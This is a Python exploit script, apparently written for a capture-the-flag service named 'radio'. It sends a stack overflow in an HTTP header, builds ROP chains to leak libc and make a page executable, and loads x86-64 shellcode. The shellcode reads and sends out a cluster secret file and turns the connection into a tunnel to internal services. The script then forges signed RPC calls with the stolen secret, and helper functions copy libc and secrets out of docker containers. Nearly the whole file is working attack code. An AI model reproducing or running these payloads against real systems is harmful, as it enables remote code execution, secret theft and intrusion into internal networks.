#!/usr/bin/env python3
"""In-process RCE + secret exfil + reusable RPC tunnel PoC for the radio Front.

No shell, no interpreter, no network egress from Front: the payload is raw
x86-64 shellcode executed inside the Front process. It locates its own client
socket (getpeername scan), reads cluster_secret, can exfiltrate it, and acts as
a reusable TCP tunnel to the internal services so the attacker can speak signed
RPC with the leaked network secret.
"""
import hashlib, hmac as hm, os, socket, struct, time
from pwn import asm, context, ELF, flat, p64

context.log_level = "error"; context.arch = "amd64"

# ---- Front v1 layout (EXEC, no PIE, static OpenSSL) ------------------------
OFFSET = 232
POP_RDI_RBP = 0x40F155; POP_RSI = 0x485e66; POP_RDX = 0x48c4d4; POP_RCX = 0x44894b
PAGE = 0x88d000
LIBDIR = os.environ.get("RADIO_TARGETS", "/tmp/radio_targets")
LIBC = os.environ.get("FRONT_LIBC")

_l = None


def _libc():
    """libc of the shipped v1 image, loaded on demand. If there is no local
    copy, it is copied out of the running front container, so the PoC needs no
    pre-populated /tmp/radio_targets."""
    global _l
    if _l is None:
        _l = ELF(LIBC or ensure_libc(1), checksec=False)
    return _l
_plt = {"send": 0x40A350, "recv": 0x40A1F0, "fcntl": 0x40A3E0, "pause": 0x40A030, "write": 0x40A230, "read": 0x40AAF0, "poll": 0x40AB80, "signal": 0x40A8D0}
_got_write = 0x889140

# ---- shellcode --------------------------------------------------------------
SC_SOURCE = r"""
.intel_syntax noprefix
    /* r15 = our client socket: highest fd whose getpeername() succeeds */
    mov r15, 48
scan:
    mov dword ptr [rsp-0x2f0], 16
    mov eax, 52                 /* getpeername */
    mov edi, r15d
    lea rsi, [rsp-0x300]
    lea rdx, [rsp-0x2f0]
    syscall
    test rax, rax
    jz found
    dec r15
    cmp r15, 3
    jge scan
    jmp exit
found:
    /* ---- exfiltrate cluster_secret to the client (r15) ------------------ */
    lea rdi, [rip+exfil_buf]
    cld
    xor eax, eax
    mov ecx, 8
    rep stosq                       /* zero 64-byte buffer */
    mov eax, 2                      /* open */
    lea rdi, [rip+secret_path]
    xor esi, esi                    /* O_RDONLY */
    xor edx, edx
    syscall
    test rax, rax
    js no_secret
    mov r12, rax
    xor eax, eax                    /* read */
    mov edi, r12d
    lea rsi, [rip+exfil_buf]
    mov edx, 64
    syscall
    mov r14, rax
    mov eax, 3                      /* close */
    mov edi, r12d
    syscall
no_secret:
    mov eax, 1                      /* send 64 bytes (secret or zeros) */
    mov edi, r15d
    lea rsi, [rip+exfil_buf]
    mov edx, 64
    syscall
outer:
    /* make the client socket blocking so read() waits for the handshake */
    mov eax, 72                /* fcntl */
    mov edi, r15d
    mov esi, 4                 /* F_SETFL */
    xor edx, edx               /* clear O_NONBLOCK */
    syscall
    /* handshake: [u8 name_len][name][u16 port(net)] -- resolve the Docker
       service name over the embedded DNS (127.0.0.11) from inside front, so
       the attacker never needs the victim's internal IPs or docker access. */
    xor eax, eax               /* read name_len */
    mov edi, r15d
    lea rsi, [rsp-0x600]
    mov edx, 1
    syscall
    cmp rax, 1
    jne exit
    movzx ecx, byte ptr [rsp-0x600]
    test ecx, ecx
    jz exit
    cmp ecx, 16
    ja exit
    xor eax, eax               /* read the name */
    mov edi, r15d
    lea rsi, [rsp-0x5f0]
    mov edx, ecx
    syscall
    movzx ecx, byte ptr [rsp-0x600]
    cmp rax, rcx
    jne exit
    xor eax, eax               /* read the port (network order) */
    mov edi, r15d
    lea rsi, [rsp-0x640]
    mov edx, 2
    syscall
    cmp rax, 2
    jne exit

    /* ---- build a DNS A query for the name ----------------------------- */
    lea rdi, [rsp-0x700]
    xor eax, eax
    mov ecx, 8
    cld
    rep stosq
    lea rdi, [rsp-0x700]
    mov dword ptr [rdi], 0x00010000
    mov dword ptr [rdi+4], 0x00000100
    mov dword ptr [rdi+8], 0
    movzx ecx, byte ptr [rsp-0x600]
    mov byte ptr [rdi+12], cl
    mov r8, rdi
    lea r9, [rdi+13]
    lea rsi, [rsp-0x5f0]
    mov rdi, r9
    rep movsb
    mov byte ptr [rdi], 0
    mov dword ptr [rdi+1], 0x01000100
    lea r14, [rdi+5]
    sub r14, r8                /* r14 = query length */

    mov word ptr [rsp-0x680], 2
    mov word ptr [rsp-0x67e], 0x3500       /* 127.0.0.11:53 */
    mov dword ptr [rsp-0x67c], 0x0b00007f
    mov qword ptr [rsp-0x678], 0

    mov eax, 41                /* socket(AF_INET, SOCK_DGRAM) */
    mov edi, 2
    mov esi, 2
    xor edx, edx
    syscall
    mov r12, rax
    mov eax, 44                /* sendto */
    mov edi, r12d
    lea rsi, [rsp-0x700]
    mov edx, r14d
    xor r10d, r10d
    lea r8, [rsp-0x680]
    mov r9d, 16
    syscall
    mov eax, 45                /* recvfrom */
    mov edi, r12d
    lea rsi, [rsp-0x900]
    mov edx, 512
    xor r10d, r10d
    xor r8d, r8d
    xor r9d, r9d
    syscall
    mov r14, rax
    mov eax, 3                 /* close(dns) */
    mov edi, r12d
    syscall
    test r14, r14
    jle dns_fail
    movzx ecx, byte ptr [rsp-0x600]
    lea rdx, [rcx+rcx+30]      /* docker echoes the name uncompressed */
    mov rax, r14
    sub rax, rdx
    cmp rax, 4
    jb dns_fail
    lea rsi, [rsp-0x900]
    add rsi, rdx
    mov eax, dword ptr [rsi]   /* resolved IPv4 */
    mov dword ptr [rsp-0x31c], eax

    mov eax, 41                /* socket(AF_INET, SOCK_STREAM) */
    mov edi, 2
    mov esi, 1
    xor edx, edx
    syscall
    mov r13, rax
    mov word ptr [rsp-0x320], 2
    mov ax, word ptr [rsp-0x640]
    mov word ptr [rsp-0x31e], ax
    mov qword ptr [rsp-0x318], 0
    mov eax, 42                /* connect */
    mov edi, r13d
    lea rsi, [rsp-0x320]
    mov edx, 16
    syscall
    mov byte ptr [rsp-0x2e0], 0
    test rax, rax
    jns send_status
    mov byte ptr [rsp-0x2e0], 0xff
    jmp send_status
dns_fail:
    mov byte ptr [rsp-0x2e0], 0xff
send_status:
    mov eax, 1                 /* write status byte */
    mov edi, r15d
    lea rsi, [rsp-0x2e0]
    mov edx, 1
    syscall
    cmp byte ptr [rsp-0x2e0], 0
    jne outer
proxy:
    mov dword ptr [rsp-0x340], r15d
    mov word ptr [rsp-0x33c], 1
    mov word ptr [rsp-0x33a], 0
    mov dword ptr [rsp-0x338], r13d
    mov word ptr [rsp-0x334], 1
    mov word ptr [rsp-0x332], 0
    mov eax, 7                 /* poll */
    lea rdi, [rsp-0x340]
    mov esi, 2
    mov edx, -1
    syscall
    mov ax, word ptr [rsp-0x33a]
    test ax, ax
    jz chk_t
    xor eax, eax               /* read attacker */
    mov edi, r15d
    lea rsi, [rsp-0x200]
    mov edx, 0x1000
    syscall
    test rax, rax
    jle exit
    mov r14, rax
    mov eax, 1                 /* write target */
    mov edi, r13d
    lea rsi, [rsp-0x200]
    mov edx, r14d
    syscall
chk_t:
    mov ax, word ptr [rsp-0x332]
    test ax, ax
    jz proxy
    xor eax, eax               /* read target */
    mov edi, r13d
    lea rsi, [rsp-0x200]
    mov edx, 0x1000
    syscall
    test rax, rax
    jle end_sess
    mov r14, rax
    mov eax, 1                 /* write attacker */
    mov edi, r15d
    lea rsi, [rsp-0x200]
    mov edx, r14d
    syscall
    jmp proxy
end_sess:
    mov eax, 3                 /* close(target) */
    mov edi, r13d
    syscall
    jmp outer
exit:
    mov eax, 60
    xor edi, edi
    syscall
secret_path:
    .asciz "/run/radio-secrets/cluster_secret"
exfil_buf:
    .space 64
"""
SC = asm(SC_SOURCE)


def payload_leak():
    c = b""
    for fd in range(3, 25):
        c += p64(POP_RDI_RBP) + p64(fd) + p64(0)
        c += p64(POP_RSI) + p64(_got_write)
        c += p64(POP_RDX) + p64(8)
        c += p64(POP_RCX) + p64(0x4000)
        c += p64(_plt["send"])
    c += p64(0x4141414141414141)  # crash this worker -> master respawns it
    return flat({OFFSET: c})


def payload_stage(mprotect):
    c = p64(POP_RDI_RBP) + p64(PAGE) + p64(0) + p64(POP_RSI) + p64(0x1000) + p64(POP_RDX) + p64(7) + p64(mprotect)
    for fd in range(3, 25):
        c += p64(POP_RDI_RBP) + p64(fd) + p64(0) + p64(POP_RSI) + p64(4) + p64(POP_RDX) + p64(0) + p64(_plt["fcntl"])
        c += p64(POP_RDI_RBP) + p64(fd) + p64(0) + p64(POP_RSI) + p64(PAGE) + p64(POP_RDX) + p64(len(SC)) + p64(POP_RCX) + p64(0) + p64(_plt["recv"])
    c += p64(PAGE)
    return flat({OFFSET: c})


def _send_overflow(payload, host, port, timeout=6):
    s = socket.create_connection((host, port), timeout=timeout)
    s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nX-Client-Token: %d:%s\r\nConnection: keep-alive\r\n\r\n"
              % (len(payload), payload.hex().encode()))
    return s


def _recvn(s, n, timeout=6):
    s.settimeout(timeout); b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            break
        b += c
    return b


def name_handshake(name, port):
    """Tunnel handshake: [u8 len][name][u16 port(net)]. The shellcode resolves
    the name via the container's embedded DNS; no internal IP is needed."""
    nb = name.encode() if isinstance(name, str) else name
    if not 1 <= len(nb) <= 16:
        raise ValueError("bad service name %r" % (name,))
    return bytes([len(nb)]) + nb + struct.pack("!H", port)


class Tunnel:
    """One in-process RCE; can open sequential target connections."""

    def __init__(self, host="127.0.0.1", port=8080):
        self.sA = _send_overflow(payload_leak(), host, port)
        leak = _recvn(self.sA, 8)
        self.sA.close()
        if len(leak) != 8:
            raise RuntimeError("libc leak failed")
        self.base = struct.unpack("<Q", leak)[0] - _libc().symbols["write"]
        self.mprotect = self.base + _libc().symbols["mprotect"]
        self.sB = _send_overflow(payload_stage(self.mprotect), host, port)
        time.sleep(0.4)
        self.sB.sendall(SC)
        # the shellcode exfiltrates the victim's cluster_secret (64 bytes)
        self.secret = _recvn(self.sB, 64).strip()
        self.cur = None

    def connect(self, name, port):
        """Connect (from inside front) to internal service <name>:<port>."""
        self.sB.settimeout(6)
        self.sB.sendall(name_handshake(name, port))
        st = _recvn(self.sB, 1, 6)
        if st != b"\x00":
            raise RuntimeError("connect to %s:%d failed (%r)" % (name, port, st))
        self.cur = (name, port)
        return self

    def close_target(self):
        # force the RPC server to drop: send a bogus frame (bad magic/hmac)
        self.sB.sendall(b"\x00" * 56)
        time.sleep(0.2)

    def raw(self, data, n, timeout=6):
        self.sB.sendall(data)
        return _recvn(self.sB, n, timeout)


# ---- signed RPC -------------------------------------------------------------
SVC = {"auth": 1, "social": 2, "playlist": 3, "comment": 4, "stream": 5}
MAGIC = 0x41443150; VER = 1


def rpc_frame(secret, sid, opcode, payload=b"", flags=0, rid=1):
    head = struct.pack("<IHHHHIQ", MAGIC, VER, sid, opcode, flags, len(payload), rid)
    mac = hm.new(secret, head + payload, hashlib.sha256).digest()
    return head + mac + payload


def do_rpc(tun, secret, sid, opcode, payload=b"", rid=1):
    tun.sB.sendall(rpc_frame(secret, sid, opcode, payload, rid=rid))
    hdr = _recvn(tun.sB, 56)
    magic, ver, sid2, op2, flags, plen, rid2 = struct.unpack("<IHHHHIQ", hdr[:24])
    body = _recvn(tun.sB, plen) if plen else b""
    return body


# ---- per-version environment discovery (shared by the vN PoCs) --------------
ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))


def _docker_ps():
    """[(container_name, image_tag)] for running containers."""
    import subprocess
    out = subprocess.check_output(
        ["docker", "ps", "--format", "{{.Names}}\t{{.Image}}"]).decode()
    rows = []
    for line in out.splitlines():
        if "\t" in line:
            name, image = line.split("\t", 1)
            rows.append((name, image))
    return rows


def find_container(version, svc):
    """Locate a running service container by its image tag ``radio/<svc>:vN``.

    Independent of the Compose project name, so it works both for the local
    ``radio-dist-vN`` test project and for the deployed ``radio-service``
    project (where the container name carries no version at all).
    """
    v = int(version)
    img = "radio/%s:v%d" % (svc, v)
    rows = _docker_ps()
    for name, image in rows:
        if image == img:
            return name
    # tolerate a registry/repository prefix, e.g. docker.io/radio/social:v3
    for name, image in rows:
        if image.rsplit("/", 1)[-1] == "%s:v%d" % (svc, v):
            return name
    raise RuntimeError("no running v%d %s container (image %s)" % (v, svc, img))


def ensure_libc(version, path=None):
    """Return a local path to the image's libc for offset math, extracting it
    from the running front container if it is not already on disk."""
    import subprocess
    v = int(version)
    path = path or os.environ.get("RADIO_TARGETS_LIBC_V%d" % v) \
        or os.path.join(LIBDIR, "libc_v%d.so.6" % v)
    if os.path.exists(path) and os.path.getsize(path) > 0:
        return path
    here = os.path.dirname(os.path.abspath(__file__))
    for cand in ("libc.so.6", "libc_v%d.so.6" % v):
        bundled = os.path.join(here, cand)
        if os.path.exists(bundled) and os.path.getsize(bundled) > 0:
            return bundled
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    name = find_container(v, "front")
    subprocess.check_call(
        ["docker", "cp", "%s:/lib/x86_64-linux-gnu/libc.so.6" % name, path],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    return path


def find_auth(version):
    return find_container(version, "auth")


def auth_ip(name):
    import subprocess, json
    out = subprocess.check_output(["docker", "inspect", "-f",
        "{{json .NetworkSettings.Networks}}", name]).decode()
    nets = json.loads(out)
    for k, v in nets.items():                 # prefer the network shared with front
        if k.endswith("_app") and v.get("IPAddress"):
            return v["IPAddress"]
    for v in nets.values():
        if v.get("IPAddress"):
            return v["IPAddress"]
    raise RuntimeError("no IPv4 for %s" % name)


def service_ip(version, svc):
    """IPv4 of <svc> on the internal network shared with front."""
    return auth_ip(find_container(version, svc))


def find_secret(version):
    """Organizer-side shortcut only (the exploits themselves steal the secret
    via the front RCE). Prefer a local secrets file, else copy it out of the
    running container's per-VM secret volume."""
    for pat in ("deploy/v%d/secrets/cluster_secret" % version,
                "dist/v%d/secrets/cluster_secret" % version):
        p = os.path.join(ROOT, pat)
        if os.path.exists(p):
            return open(p).read().strip().encode()
    import subprocess, tempfile
    name = find_container(version, "auth")
    fd, tmp = tempfile.mkstemp()
    os.close(fd)
    try:
        subprocess.check_call(
            ["docker", "cp", "%s:/run/radio-secrets/cluster_secret" % name, tmp],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        return open(tmp, "rb").read().strip()
    finally:
        os.unlink(tmp)


if __name__ == "__main__":
    host = os.environ.get("RADIO_HOST", "127.0.0.1"); port = int(os.environ.get("RADIO_PORT", "8080"))
    import sys
    target = sys.argv[1] if len(sys.argv) > 1 else "auth"
    tip = sys.argv[2] if len(sys.argv) > 2 else "127.0.0.1"; tport = int(sys.argv[3]) if len(sys.argv) > 3 else 9001
    t = Tunnel(host, port)
    print("libc base", hex(t.base))
    print("stolen cluster_secret:", t.secret.decode(errors="replace"))
    t.connect(tip, tport)
    name = b"admin" + b"\x00" * 27
    resp = do_rpc(t, t.secret, 1, 5, name)
    print("LOOKUP_USERNAME resp:", resp.hex())
